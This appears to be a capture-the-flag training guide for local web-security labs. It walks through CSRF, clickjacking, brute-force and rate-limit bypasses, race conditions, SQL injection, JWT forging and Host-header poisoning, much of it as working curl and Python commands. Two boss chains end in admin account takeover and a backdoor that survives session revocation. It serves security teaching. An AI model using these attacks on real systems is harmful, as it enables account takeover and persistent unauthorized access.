**Scenario:**
The account-settings email-change endpoint has no CSRF protection. Use a real, working CSRF proof-of-concept to change a "victim's" email to one you control, then use "Forgot password" to fully take over the account.

**Tools:**
- **Burp Suite** — capture the `/account/change-email` request and note there's no CSRF token anywhere in it — a strong signal on its own. Burp's "Engagement tools → Generate CSRF PoC" can also build this same kind of page automatically from a captured request.
- **curl** with `-b` (a saved cookie jar) — the network-level effect of a browser auto-attaching a victim's cookie to a cross-site request is identical to sending that same request yourself with their cookie, which is exactly what's shown below.

**Walkthrough:**

```bash
curl -c victim.txt http://localhost:9003/simulate-victim-session -o /dev/null
curl -b victim.txt http://localhost:9003/whoami-email

# The CSRF itself — same effect as a victim's browser auto-attaching
# their cookie to a cross-site POST from a malicious page:
curl -b victim.txt -X POST http://localhost:9003/account/change-email -d "newEmail=attacker@evil.com"

curl -b victim.txt http://localhost:9003/whoami-email   # now shows attacker@evil.com

# Complete the takeover:
curl -X POST http://localhost:9003/forgot-password -d "email=attacker@evil.com"
# check server console for the reset token
curl -X POST http://localhost:9003/reset-password -d "token=<token>&newPassword=fully-owned-now"
```

---

## 12. Clickjacking

### 12.1 Clickjacking — Easy

**Port:** `9101`  |  **Flag:** `FLAG{clickjacking_easy_ok}`

**Scenario:**
Use the included clickjacking PoC to trick a "logged in" session into clicking the real Delete Account button while believing they're claiming a prize.

**Tools:**
- **Burp Suite → Engagement Tools → Generate CSRF/Clickjacking PoC** — Burp can auto-generate a page like this one directly from a captured request.
- **Browser DevTools** — inspect the iframe's opacity and positioning to understand how the overlay is aligned.
- **curl** — for confirming the header (or lack of it) directly: `curl -i http://localhost:9101/account | grep -i frame`.

**Walkthrough:**

```bash
curl -i http://localhost:9101/account | grep -i "x-frame\|content-security"
# no output at all — confirms no frame protection

# The click's real HTTP effect (what actually happens server-side
# when the framed button is clicked):
curl -b victim_cookies.txt -X POST http://localhost:9101/account/delete
```

---

### 12.2 Clickjacking — Medium

**Port:** `9102`  |  **Flag:** `FLAG{clickjacking_medium_ok}`

**Scenario:**
The page now includes a client-side frame-buster script. Get the click through anyway.

**Tools:**
- **Browser DevTools** — open the iframe's console (right-click inside the framed area → Inspect) and confirm no script output/errors from the framed page appear at all — proof the buster script never executed.
- **Burp Suite** — same PoC-generation tooling as the easy tier; the key addition here is the `sandbox` attribute.

**Walkthrough:**

```bash
# Confirm there's still no header-based protection:
curl -i http://localhost:9102/account | grep -i "x-frame\|content-security"

# Confirm the frame-buster script is present in the source:
curl http://localhost:9102/account | grep -A1 "frame buster"

# The click's real HTTP effect once the buster is neutralized:
curl -b victim_cookies.txt -X POST http://localhost:9102/account/delete
```

---

### 12.3 Clickjacking — Hard

**Port:** `9103`  |  **Flag:** `FLAG{clickjacking_hard_ok}`

**Scenario:**
`/account` is properly protected now — confirm that first (a real browser will refuse to even render it in a frame). Find the other route that performs the same action without protection.

**Tools:**
- **Burp Suite / a spidering tool (e.g. `gobuster`, `ffuf`)** — real recon for this bug class involves discovering every route that might duplicate a protected page's functionality, not just testing the one you were told about. Try common legacy naming patterns: `-legacy`, `-old`, `-v1`, `/mobile/...`, `/api/v1/...`.
- **Browser DevTools console** — try framing `/account` directly first; you'll see a real, visible frame-ancestors/X-Frame-Options violation logged by the browser — useful for confirming the fix is genuine before moving on.

**Walkthrough:**

```bash
# Confirm the fix is real:
curl -i http://localhost:9103/account | grep -i "x-frame\|content-security"

# Confirm the legacy route has nothing:
curl -i http://localhost:9103/account-legacy | grep -i "x-frame\|content-security"
# no output — unprotected

curl -b victim_cookies.txt -X POST http://localhost:9103/account/delete
```

---

# Category 02 — Rate Limiting

7 vulnerability classes × 3 tiers = 21 labs, plus 1 boss app (ThrottleBank).

---

## 1. Login Credential Stuffing

### 1.1 Login Credential Stuffing — Easy

**Port:** `10001`  |  **Flag:** `FLAG{cred_stuffing_easy_ok}`

**Scenario:**
Brute-force admin's password using the provided wordlist.

**Walkthrough:**

```bash
while read pw; do
  curl -s -X POST http://localhost:10001/login -d "username=admin&password=$pw" | grep -q FLAG && echo "HIT: $pw" && break
done < ../../wordlists/passwords.txt
```

---

### 1.2 Login Credential Stuffing — Medium

**Port:** `10002`  |  **Flag:** `FLAG{cred_stuffing_medium_ok}`

**Scenario:**
A 5-attempt per-IP rate limit is enforced via `X-Real-IP`. Bypass it.

**Walkthrough:**

```bash
i=1
while read pw; do
  curl -s -X POST http://localhost:10002/login -H "X-Real-IP: 10.0.$i.1" -d "username=admin&password=$pw" | grep -q FLAG && echo "HIT: $pw" && break
  i=$((i+1))
done < ../../wordlists/passwords.txt
```

---

### 1.3 Login Credential Stuffing — Hard

**Port:** `10003`  |  **Flag:** `FLAG{cred_stuffing_hard_ok}`

**Scenario:**
IP is taken from the real socket (no header bypass). But a successful login resets the attempt counter. Use `alice` (easy password, in wordlist) to reset, then pivot to `admin`.

**Walkthrough:**

```bash
# 1. Find alice's password (it's in the wordlist)
while read pw; do
  r=$(curl -s -X POST http://localhost:10003/login -d "username=alice&password=$pw")
  echo "$r" | grep -q "Welcome, alice" && echo "alice pw: $pw" && break
done < ../../wordlists/passwords.txt

# 2. Use alice's success to reset counter, then try admin
curl -s -X POST http://localhost:10003/login -d "username=alice&password=sunshine99"
curl -s -X POST http://localhost:10003/login -d "username=admin&password=Tr0ub4dor%263"
```

---

## 2. OTP Brute Force

### 2.1 OTP Brute Force — Easy

**Port:** `10101`  |  **Flag:** `FLAG{otp_bruteforce_easy_ok}`

**Scenario:**
Login as `jdoe/letmein`, then brute-force the 6-digit OTP. Check server console for the issued code.

**Walkthrough:**

```bash
curl -X POST http://localhost:10101/login -d "username=jdoe&password=letmein"
# check server console for the OTP, then:
curl -X POST http://localhost:10101/verify-otp -d "username=jdoe&otp=<code>"
```

---

### 2.2 OTP Brute Force — Medium

**Port:** `10102`  |  **Flag:** `FLAG{otp_bruteforce_medium_ok}`

**Scenario:**
A 4-digit OTP is issued. 10 attempts per session. Bypass by rotating session cookies.

**Walkthrough:**

```bash
# Login to get OTP issued
curl -c cookies.txt -X POST http://localhost:10102/login -d "username=jdoe&password=letmein"

# Rotate session on each guess (don't send cookie = fresh session)
for code in $(seq -w 0 9999); do
  r=$(curl -s -X POST http://localhost:10102/verify-otp -d "username=jdoe&otp=$code")
  echo "$r" | grep -q FLAG && echo "HIT: $code" && break
done
```

---

### 2.3 OTP Brute Force — Hard

**Port:** `10103`  |  **Flag:** `FLAG{otp_bruteforce_hard_ok}`

**Scenario:**
Per-account, per-device limit of 5 attempts. The `device_token` field in the request IS the rate-limit key — and it's client-supplied.

**Walkthrough:**

```bash
curl -X POST http://localhost:10103/login -d "username=jdoe&password=letmein"
# note OTP from server console, then:
for code in $(seq -w 0 9999); do
  r=$(curl -s -X POST http://localhost:10103/verify-otp \
    -d "username=jdoe&otp=$code&device_token=dev-$code")
  echo "$r" | grep -q FLAG && echo "HIT: $code" && break
done
```

---

## 3. Password Reset Exhaustion

### 3.1 Password Reset Exhaustion — Easy

**Port:** `10201`  |  **Flag:** `FLAG{reset_exhaustion_easy_ok}`

**Scenario:**
No limit on reset requests. Tokens never expire. 4-digit numeric token = 10,000 combinations.

**Walkthrough:**

```bash
curl -X POST http://localhost:10201/forgot -d "email=admin@lab.local"
# check server console for token, then brute:
for t in $(seq -w 0 9999); do
  r=$(curl -s -X POST http://localhost:10201/reset -d "token=$t&newpass=hacked")
  echo "$r" | grep -q FLAG && echo "HIT: $t" && break
done
```

---

### 3.2 Password Reset Exhaustion — Medium

**Port:** `10202`  |  **Flag:** `FLAG{reset_exhaustion_medium_ok}`

**Scenario:**
Request rate is limited (3/hr/IP). But verification is unlimited, and the 6-digit token is valid for 24 hours.

**Walkthrough:**

```bash
curl -X POST http://localhost:10202/forgot -d "email=admin@lab.local"
for t in $(seq -w 0 999999); do
  r=$(curl -s -X POST http://localhost:10202/reset -d "token=$t&newpass=hacked")
  echo "$r" | grep -q FLAG && echo "HIT: $t" && break
done
```

---

### 3.3 Password Reset Exhaustion — Hard

**Port:** `10203`  |  **Flag:** `FLAG{reset_exhaustion_hard_ok}`

**Scenario:**
Both request (3/hr) AND verification (10/token) are rate-limited. But each resend issues a fresh token and resets the verification counter. Chain resends to get 30 guesses/hour against a 4-digit code.

**Walkthrough:**

```bash
curl -X POST http://localhost:10203/forgot -d "email=admin@lab.local"
# guess 10 times
curl -X POST http://localhost:10203/forgot -d "email=admin@lab.local"  # resend, fresh token
# repeat
```

---

## 4. Registration Spam

### 4.1 Registration Spam — Easy

**Port:** `10301`  |  **Flag:** `FLAG{registration_spam_easy_ok}`

**Scenario:**
No rate limit on `POST /api/signup`. Create 20+ accounts to reveal the flag.

**Walkthrough:**

```bash
for i in $(seq 1 25); do
  curl -s -X POST http://localhost:10301/api/signup -H "Content-Type: application/json" \
    -d "{\"username\":\"user$i\",\"email\":\"u$i@test.com\",\"password\":\"x\"}" > /dev/null
done
curl http://localhost:10301/stats
```

---

### 4.2 Registration Spam — Medium

**Port:** `10302`  |  **Flag:** `FLAG{registration_spam_medium_ok}`

**Scenario:**
3 signups per IP. Bypass via rotating `X-Forwarded-For` on every request.

**Walkthrough:**

```bash
for i in $(seq 1 20); do
  curl -s -X POST http://localhost:10302/api/signup -H "Content-Type: application/json" \
    -H "X-Forwarded-For: 10.0.$i.1" \
    -d "{\"username\":\"m$i\",\"email\":\"m$i@test.com\",\"password\":\"x\"}" > /dev/null
done
curl http://localhost:10302/stats
```

---

### 4.3 Registration Spam — Hard

**Port:** `10303`  |  **Flag:** `FLAG{registration_spam_hard_ok}`

**Scenario:**
Bypass both IP (generous) and domain (2/domain) limits using subdomain email variations to create 10+ accounts.

**Walkthrough:**

```bash
for i in $(seq 1 12); do
  curl -s -X POST http://localhost:10303/api/signup -H "Content-Type: application/json" \
    -d "{\"username\":\"a$i\",\"email\":\"attacker@sub$i.gmail.com\",\"password\":\"x\"}" > /dev/null
done
curl http://localhost:10303/stats
```

---

## 5. API / GraphQL Batching

### 5.1 API / GraphQL Batching — Easy

**Port:** `10401`  |  **Flag:** `FLAG{api_ratelimit_easy_ok}`

**Scenario:**
Enumerate all 1000 products to find the one with the hidden flag. No rate limit stops you.

**Walkthrough:**

```bash
for i in $(seq 1 1000); do
  r=$(curl -s "http://localhost:10401/api/product/$i")
  echo "$r" | grep -q "FLAG" && echo "Found at $i: $r" && break
done
```

---

### 5.2 API / GraphQL Batching — Medium

**Port:** `10402`  |  **Flag:** `FLAG{api_ratelimit_medium_ok}`

**Scenario:**
10 requests/min/key. But `POST /api/keys` has no rate limit — get unlimited keys, rotate through them.

**Walkthrough:**

```bash
for i in $(seq 1 500); do
  KEY=$(curl -s -X POST http://localhost:10402/api/keys | python3 -c "import json,sys; print(json.load(sys.stdin)['api_key'])")
  r=$(curl -s "http://localhost:10402/api/product/$i" -H "X-Api-Key: $KEY")
  echo "$r" | grep -q "FLAG" && echo "Found at $i: $r" && break
done
```

---

### 5.3 API / GraphQL Batching — Hard

**Port:** `10403`  |  **Flag:** `FLAG{graphql_batching_hard_ok}`

**Scenario:**
5 HTTP requests/minute. 200 users to check. Sequential = 40 minutes. One batched query = instant.

**Walkthrough:**

```bash
python3 -c "
ops = ' '.join([f'u{i}: user(id: {i}) {{ id secret }}' for i in range(1,201)])
import json; print(json.dumps({'query': ops}))
" | curl -s -X POST http://localhost:10403/graphql \
  -H 'Content-Type: application/json' -d @- | python3 -c "
import json,sys
for k,v in json.load(sys.stdin).get('data',{}).items():
    if v and v.get('secret'): print(f'FLAG at {k}:', v['secret'])
"
```

---

## 6. Race Conditions

### 6.1 Race Conditions — Easy

**Port:** `10501`  |  **Flag:** `FLAG{race_condition_easy_ok}`

**Scenario:**
Coupon `SAVE50` should be redeemable once. Race 10+ parallel requests to redeem it multiple times.

**Walkthrough:**

```bash
python3 -c "
import urllib.request, json, threading
def redeem():
    req = urllib.request.Request('http://localhost:10501/api/redeem',
        data=b'code=SAVE50&user=attacker',
        headers={'Content-Type': 'application/x-www-form-urlencoded'})
    with urllib.request.urlopen(req) as r: print(json.loads(r.read()).get('flag',''))
threads = [threading.Thread(target=redeem) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
"
```

---

### 6.2 Race Conditions — Medium

**Port:** `10502`  |  **Flag:** `FLAG{race_condition_medium_ok}`

**Scenario:**
Alice has $100. Transfer $90 twice in parallel — both requests pass the balance check before either deducts.

**Walkthrough:**

```bash
python3 -c "
import urllib.request, json, threading
def transfer():
    req = urllib.request.Request('http://localhost:10502/api/transfer',
        data=b'from=alice&to=attacker&amount=90',
        headers={'Content-Type': 'application/x-www-form-urlencoded'})
    with urllib.request.urlopen(req) as r:
        d=json.loads(r.read())
        if d.get('flag'): print('FLAG:', d['flag'])
threads = [threading.Thread(target=transfer) for _ in range(10)]
for t in threads: t.start()
for t in threads: t.join()
"
```

---

### 6.3 Race Conditions — Hard

**Port:** `10503`  |  **Flag:** `FLAG{race_condition_hard_ok}`

**Scenario:**
One free trial per account. Login as `jdoe/letmein`, claim the trial in parallel — non-atomic check-then-write allows multiple claims.

**Walkthrough:**

```bash
curl -c cookies.txt -X POST http://localhost:10503/login -d "username=jdoe&password=letmein"
python3 -c "
import urllib.request, json, threading
jar = __import__('http.cookiejar', fromlist=['CookieJar']).CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
opener.open(urllib.request.Request('http://localhost:10503/login',
    data=b'username=jdoe&password=letmein',
    headers={'Content-Type': 'application/x-www-form-urlencoded'}))
def claim():
    r = opener.open(urllib.request.Request('http://localhost:10503/api/claim-trial',
        data=b'', headers={'Content-Type':'application/x-www-form-urlencoded'}))
    d=json.loads(r.read())
    if d.get('flag'): print('FLAG:', d['flag'])
threads = [threading.Thread(target=claim) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
"
```

---

## 7. Distributed Rate-Limit Bypass

### 7.1 Distributed Rate-Limit Bypass — Easy

**Port:** `10601`  |  **Flag:** `FLAG{distributed_bypass_easy_ok}`

**Scenario:**
Rate limit keys on `User-Agent` only. Rotate it on every request.

**Walkthrough:**

```bash
for i in $(seq 1 10); do
  curl -s -X POST http://localhost:10601/login -d "username=admin&password=S3cret!" \
    -H "User-Agent: Browser-$i" | grep -q FLAG && echo "HIT" && break
done
```

---

### 7.2 Distributed Rate-Limit Bypass — Medium

**Port:** `10602`  |  **Flag:** `FLAG{distributed_bypass_medium_ok}`

**Scenario:**
Rate limit keys on `X-Forwarded-For` + `User-Agent`. Both are client-controlled. Rotate both simultaneously.

**Walkthrough:**

```bash
for i in $(seq 1 10); do
  curl -s -X POST http://localhost:10602/login -d "username=admin&password=S3cret!" \
    -H "X-Forwarded-For: 10.$i.0.1" -H "User-Agent: UA-$i" | grep -q FLAG && echo "HIT" && break
done
```

---

### 7.3 Distributed Rate-Limit Bypass — Hard

**Port:** `10603`  |  **Flag:** `FLAG{distributed_bypass_hard_ok}`

**Scenario:**
Rate limit is a SHA-256 fingerprint of 5 headers: real IP (immutable) + UA + Accept-Language + Accept-Encoding + `X-Client-Version`. Identify which headers contribute via `/api/fingerprint`, then rotate any one.

**Walkthrough:**

```bash
curl http://localhost:10603/api/fingerprint
for i in $(seq 1 10); do
  curl -s -X POST http://localhost:10603/login -d "username=admin&password=S3cret!" \
    -H "X-Client-Version: v$i.0" | grep -q FLAG && echo "HIT" && break
done
```

---


# Boss App Walkthroughs

Boss apps chain multiple bugs from their category into one realistic,
multi-stage attack. Full stage-by-stage breakdowns below (condensed from
each app's own README.md — read that file directly for the complete
version with hints and the "what's actually happening" explanations).

## Boss App 1 — SocialConnect (Category 01-auth, port 9000)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express / sql.js
**Port:** 9000

---

## Scenario

SocialConnect is a fast-growing social SaaS platform. Their dev team has been shipping fast and their auth code shows it. You're doing a black-box assessment — you only know the base URL. No credentials, no source code.

Your objective: **full admin account takeover with persistent access**, even surviving a password reset.

There are **4 distinct vulnerabilities** to chain. Each one on its own is interesting — chained together, they get you full control.

---

## Starting Point

```bash
chmod +x run.sh
./run.sh   # port 9000
```

Visit: `http://localhost:9000`

Point Burp Suite at your browser before you start — every request matters.

---

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — for intercepting and modifying every step
- **jwt_tool** — `python3 jwt_tool.py <token> -C -d wordlists/jwt-secrets.txt`
- **hashcat** — `hashcat -m 16500 token.txt wordlists/jwt-secrets.txt`
- **curl** — for scripting stages once you've confirmed them manually

---

## Attack Stages

Work through these in order. Each stage unlocks the next.

### Stage 1 — Recon

You know there's a login form. You know nothing about which accounts exist.

**Objective:** Confirm that an account named `admin` exists.

**Flag:** No flag here — this is pure recon. Confirmation is in the error messages.

**Hints:**
1. Try logging in with a completely made-up username. Note the exact error message.
2. Try logging in with `admin` and a wrong password. Compare the error message.

---

### Stage 2 — Initial Access

You know `admin` exists. Now get in.

**Objective:** Reach the `/admin` panel.

**Two paths exist** — either one works:

**Path A — SQL Injection:**
The login form builds its SQL query with raw string concatenation. No parameterization.

```bash
# Confirm the injection point:
curl -s -X POST http://localhost:9000/login \
  -d "username=admin'--&password=x" -v 2>&1 | grep -i location

# Then visit /admin
```

**Path B — Mass Assignment:**
The JSON signup API at `/api/signup` spreads the entire request body onto the new user object.

```bash
curl -X POST http://localhost:9000/api/signup \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","email":"a@x.com","password":"x","role":"admin"}'
```

**Flag (Stage 2):** `SC{sqli_mass_assign_got_admin_access_stage2}`
Appears in the Admin panel once you reach it.

---

### Stage 3 — Privilege Escalation

You're admin — but there's a `/superadmin` endpoint that requires a JWT with `role: superadmin`. Your current JWT says `role: admin`.

**Objective:** Forge a `superadmin` JWT to access `/superadmin`.

1. Visit `/settings` or `/api/token` to get your current JWT.
2. The JWT uses HS256. Grab it and crack the signing secret:

```bash
# With jwt_tool:
python3 jwt_tool.py <your JWT> -C -d wordlists/jwt-secrets.txt

# With hashcat:
hashcat -m 16500 <your JWT> wordlists/jwt-secrets.txt
```

3. With the cracked secret, forge a new token with `role: superadmin`:

```bash
python3 -c "
import hmac, hashlib, base64, json, time

def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()

secret = '<cracked secret>'
h = {'alg':'HS256','typ':'JWT'}
p = {'username':'admin','role':'superadmin','iat': int(time.time())}
si = f'{b64url(h)}.{b64url(p)}'.encode()
sig = hmac.new(secret.encode(), si, hashlib.sha256).digest()
print(si.decode() + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"
```

4. Use the forged token:

```bash
curl http://localhost:9000/superadmin \
  -H "Authorization: Bearer <forged token>"
```

**Flag (Stage 3):** `SC{jwt_secret_cracked_superadmin_forged_stage3}`
Visible in the `/superadmin` panel.

---

### Stage 4 — Persistent Access (OAuth CSRF)

You have admin now, but if the admin resets their password you're locked out. Make your access permanent.

**Objective:** Link YOUR own Google identity to the admin account, so you can log in even after a password change.

The `/oauth/callback` endpoint:
- Links a `google_id` to whatever session cookie is present in the request
- **Never checks a `state` parameter** — there is no CSRF protection

**The attack:**
1. While logged in as admin (session cookie active), craft a direct callback URL:

```bash
curl -b admin_cookies.txt \
  "http://localhost:9000/oauth/callback?code=ANYTHING&google_id=attacker@gmail.com"
```

2. This silently links `attacker@gmail.com` to the admin account.

3. Now log in as the attacker via Google — even without knowing the admin password:

```bash
curl -c final_cookies.txt \
  "http://localhost:9000/oauth/callback?code=ANYTHING&google_id=attacker@gmail.com"

curl -b final_cookies.txt http://localhost:9000/admin
```

**FINAL FLAG:** `SC{full_chain_complete_oauth_csrf_persistence_gg}`

---

## Chain Summary

```
[Recon]         Username enumeration → confirm admin exists
    ↓
[Initial Access] SQLi login bypass OR mass-assignment signup → admin role
    ↓
[Escalation]    JWT weak secret cracked → forge superadmin token → see platform secrets
    ↓
[Persistence]   OAuth CSRF (no state param) → link own Google identity to admin account
    ↓
[Owned]         Log in via your own Google account → full, persistent admin access
```

---

## What's Actually Vulnerable

| Bug | Location | Class |
|-----|----------|-------|
| User enumeration | `POST /login` — different error for invalid user vs wrong password | OWASP A07 |
| SQL injection | `POST /login` — raw string concatenation into SQL query | OWASP A03 |
| Mass assignment | `POST /api/signup` — `{ role: 'user', ...body }` | OWASP A08 |
| JWT weak secret | `signJwt()` — HS256 with `sc2024!` as the HMAC key | OWASP A02 |
| OAuth CSRF | `GET /oauth/callback` — no state param, links identity to current session | OWASP A01 |

---

## Progress Check

```bash
curl -s -b your_cookies.txt http://localhost:9000/api/chain-status
```

Returns your current role, linked Google account, and hints for the next step.

---

## Boss App 2 — InternalHub (Category 01-auth, port 8999)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Port:** 8999

---

## Scenario

InternalHub is Acme Corp's internal employee intranet. You're doing a black-box
assessment against the IT support team's account (`msato`). No credentials, no
source code.

Your objective isn't just "get admin." It's a **persistent backdoor that
survives the admin's own incident-response recovery attempt** — i.e. even
after the admin notices something is wrong and hits the "Revoke All Sessions"
panic button, your access should still work.

There are **4 distinct vulnerabilities** to chain.

---

## Starting Point

```bash
chmod +x run.sh
./run.sh   # port 8999
```

Visit: `http://localhost:8999`

Point Burp Suite at your browser before you start.

---

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — to inspect `Set-Cookie` behavior across
  `/login` vs `/magic-login`, and to replay the CSRF-able device-trust request
- **curl** — every stage below is fully curl-scriptable
- **A browser** — optional, only needed to *see* the clickjacking PoC render;
  not required to solve the chain

---

## Attack Stages

Work through these in order.

### Stage 1 — Session Fixation via the Emergency Access link

The normal username/password login is genuinely fixed: it regenerates the
session ID and destroys the old one on success. But InternalHub also has an
"Emergency IT Access" magic-link flow, added later by a different team, that
authenticates whatever session cookie is already present **without**
regenerating it.

A pre-seeded demo token represents one you obtained via a leaked/forwarded
emergency-access email: `emergency-access-9f8e7d6c`.

**Objective:** Reach `/dashboard` as `msato` using a session ID *you* chose.

```bash
# Pick your own session ID first, then use it with the magic link:
curl -s -b "ih_session=attacker-fixed-alpha123" \
  "http://localhost:8999/magic-login?token=emergency-access-9f8e7d6c"

curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/dashboard
```

**Flag (Stage 1):** `IH{magic_link_session_fixation_got_admin_stage1}`

---

### Stage 2 — Logout doesn't actually revoke the session

`/logout` only clears the cookie in the HTTP response — it never deletes the
session record server-side. So a party who already knows the session ID (you,
from Stage 1) keeps working even after a "logout" happens.

**Objective:** Prove the same fixed session ID from Stage 1 still works after
hitting `/logout`.

```bash
curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/logout

# Same old cookie, ignored the clear — should still succeed:
curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/dashboard
```

If `/dashboard` still returns your session instead of a 401, you've confirmed
the bug — logout was cosmetic.

---

### Stage 3 — JWT Algorithm Confusion → superadmin

Your fixed session only has `role: support`. The internal secrets API
requires `role: superadmin` — a role no real account ever holds; it only
exists as a JWT claim for break-glass access.

Tokens are RS256-signed, and the public key is exposed at
`/keys/public.pem` (expected — other internal services need it to verify
tokens independently). But `verifyToken()` lets the token's own `alg` header
pick the verification path: if `alg: HS256`, it HMACs using the public key
*text* as the secret — which isn't secret at all.

**Objective:** Forge a `role: superadmin` token and read `/api/internal/secrets`.

```bash
curl -s -b "ih_session=attacker-fixed-alpha123" http://localhost:8999/api/token
curl -s http://localhost:8999/keys/public.pem -o pubkey.pem

python3 -c "
import hmac, hashlib, base64, json, time

def b64url(d):
    return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()

pubkey = open('pubkey.pem', 'rb').read()
h = {'alg': 'HS256', 'typ': 'JWT'}
p = {'username': 'msato', 'role': 'superadmin', 'iat': int(time.time())}
signing_input = f'{b64url(h)}.{b64url(p)}'.encode()
sig = hmac.new(pubkey, signing_input, hashlib.sha256).digest()
print(signing_input.decode() + '.' + base64.urlsafe_b64encode(sig).rstrip(b'=').decode())
"
```

```bash
curl -s http://localhost:8999/api/internal/secrets \
  -H "Authorization: Bearer <forged token>"
```

**Flag (Stage 3):** `IH{jwt_alg_confusion_superadmin_stage3}`
Returned in the JSON body.

---

### Stage 4 — Clickjacking the recovery button → permanent backdoor

`/account/security` has no `X-Frame-Options` or `frame-ancestors` — nothing
in this app sets those headers anywhere. That page has two buttons:
**"Revoke All Sessions"** (the genuine recovery action) and **"Trust This
Device"** (meant for the user's own browser, but has no re-auth, no CSRF
token, and accepts a client-supplied key identifier instead of generating
one).

`public/clickjack-poc.html` shows the real visual attack: an invisible
iframe of `/account/security` positioned so the real "Trust This Device"
button sits exactly under a decoy "Claim Now" label. When the admin,
thinking they're about to hit "Revoke All Sessions" after noticing
something's wrong, instead loads that page and clicks through the decoy,
they actually submit the hidden trust-device form.

**Objective:** Get your own chosen device key trusted, then prove it still
works *after* the admin's real revoke-all call.

```bash
# Simulate the real admin visiting their own security page:
curl -s -c admin_cookies.txt http://localhost:8999/simulate-admin-security-visit -o /dev/null

# This is the request the hidden iframe form fires when the disguised
# button is clicked — attacker pre-chose the key value:
curl -s -b admin_cookies.txt -X POST http://localhost:8999/account/security/trust-device \
  -d "preferred_key=attacker-chosen-backdoor-abc123"

# Now the admin does their real recovery — revoke everything:
curl -s -b admin_cookies.txt -X POST http://localhost:8999/account/security/revoke-all

# Your backdoor key was never touched by that revocation:
curl -s http://localhost:8999/api/internal/secrets \
  -H "Authorization: Bearer attacker-chosen-backdoor-abc123"
```

**FINAL FLAG:** `IH{clickjacked_trust_device_permanent_backdoor_final}`
Returned in the JSON body — and note your Stage 1 fixed session
(`attacker-fixed-alpha123`) is now dead, killed by the same revoke-all call.
Only the backdoor key survived, which is the whole point.

---

## Chain Summary

```
[Initial Access]  Session fixation on the magic-link flow → land on /dashboard as msato
      ↓
[False Recovery]  Admin's own /logout never invalidates the session server-side
      ↓
[Escalation]      JWT algorithm confusion (public key used as HMAC secret) → forge superadmin role
      ↓
[Persistence]     Clickjacked "Trust This Device" (CSRF-able, attacker-chosen key) → permanent backdoor
      ↓
[Owned]           Backdoor key survives the admin's real "Revoke All Sessions" → persistent, undetected access
```

---

## What's Actually Vulnerable

| Bug | Location | Class |
|-----|----------|-------|
| Session fixation | `GET /magic-login` — authenticates whatever session cookie is already present, no regeneration | OWASP A07 |
| No server-side logout | `GET /logout` — only `res.clearCookie()`, session record never deleted | OWASP A07 |
| JWT algorithm confusion | `verifyToken()` — token's own `alg` header picks RS256 vs HS256, public key reused as HMAC secret | OWASP A02 |
| Clickjacking + CSRF-able persistence | `POST /account/security/trust-device` — no frame protection anywhere, no CSRF token, client-supplied key, exempt from revocation | OWASP A01 / A05 |

---

## Progress Check

```bash
curl -s http://localhost:8999/api/chain-status
```

Returns active session/key counts and a hint for whichever stage you're on.

---

## Boss App 3 — ResetMe (Category 01-auth, port 8998)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Port:** 8998

---

## Scenario

ResetMe is Vantage Corp's account-recovery service. You're doing a black-box
assessment of the "forgot password" flow — no credentials, no support-desk
help. The target is a "protected" high-value account, `rwhitfield`, which has
extra OTP and email-confirmation steps bolted onto the normal reset flow.

Your objective: **full takeover of `rwhitfield`**, entirely through the
recovery flow. There are **4 distinct vulnerabilities** to chain — skip any
one and the protected account's extra steps hold.

---

## Starting Point

```bash
chmod +x run.sh
./run.sh   # port 8998
```

Visit: `http://localhost:8998`

Watch the server console throughout — it stands in for the real email/SMS
inbox, same as the standalone password-reset labs.

---

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — to inspect and replay each step, and to
  set the spoofed `Host` header in Stage 4
- **curl** / **python3** — every stage below is fully scriptable
- **A hash calculator** (or just `hashlib` in Python) — for Stage 2

---

## Attack Stages

Work through these in order.

### Stage 1 — Recon (User Enumeration)

**Objective:** Confirm `rwhitfield` is a real account.

```bash
curl -s -X POST http://localhost:8998/forgot-password -d "username=rwhitfield"
curl -s -X POST http://localhost:8998/forgot-password -d "username=totally-made-up-name"
```

Compare the two responses — one confirms the account exists, the other
doesn't. No flag here; this is pure recon.

---

### Stage 2 — Predictable Reset Token

Reset tokens are generated as `sha256(username + ":" + SALT)`, truncated to
32 hex chars — fully deterministic, no per-request randomness. The salt,
`vantage-2024-reset-salt`, was found hardcoded in a Vantage Corp public
GitHub commit — a real, common leak pattern.

**Objective:** Compute the token for `rwhitfield` offline and get it accepted.

```bash
python3 -c "
import hashlib
token = hashlib.sha256(b'rwhitfield:vantage-2024-reset-salt').hexdigest()[:32]
print(token)
"
```

```bash
curl -s -X POST http://localhost:8998/verify-reset-token \
  -d "username=rwhitfield&token=<computed token>"
```

**Flag (Stage 2):** `RM{predictable_reset_token_stage2}`
Returned in the JSON — along with the news that this account also needs an
OTP.

---

### Stage 3 — OTP Resend Abuse

The protected account requires a 4-digit OTP (texted to the real
`rwhitfield`) in addition to the token. You don't have their phone — but the
"resend code" endpoint has a leftover QA debug field that echoes the code
straight back in its own response.

**Objective:** Get the current OTP without ever touching a real phone.

```bash
curl -s -X POST http://localhost:8998/resend-otp -d "username=rwhitfield"
```

**Flag (Stage 3):** `RM{otp_resend_leak_stage3}`
Also returned in that response, alongside `_debug_otp` — the code you need
for the next step.

---

### Stage 4 — Host Header Injection → Full Takeover

Token and OTP both check out, but this is a protected account — the actual
password change doesn't apply immediately. Instead, a confirmation link is
emailed out, and that link is built from the raw `Host` header of your
`/reset-password` request, with no validation at all.

**Objective:** Poison the `Host` header so the confirmation link (and its
token) prints to the console pointing at a domain you control — then use
that token to finalize the takeover.

```bash
curl -s -X POST http://localhost:8998/reset-password \
  -H "Host: attacker-controlled-domain.evil" \
  -d "username=rwhitfield&token=<token from stage 2>&otp=<otp from stage 3>&newPassword=PwnedByAttacker123!"
```

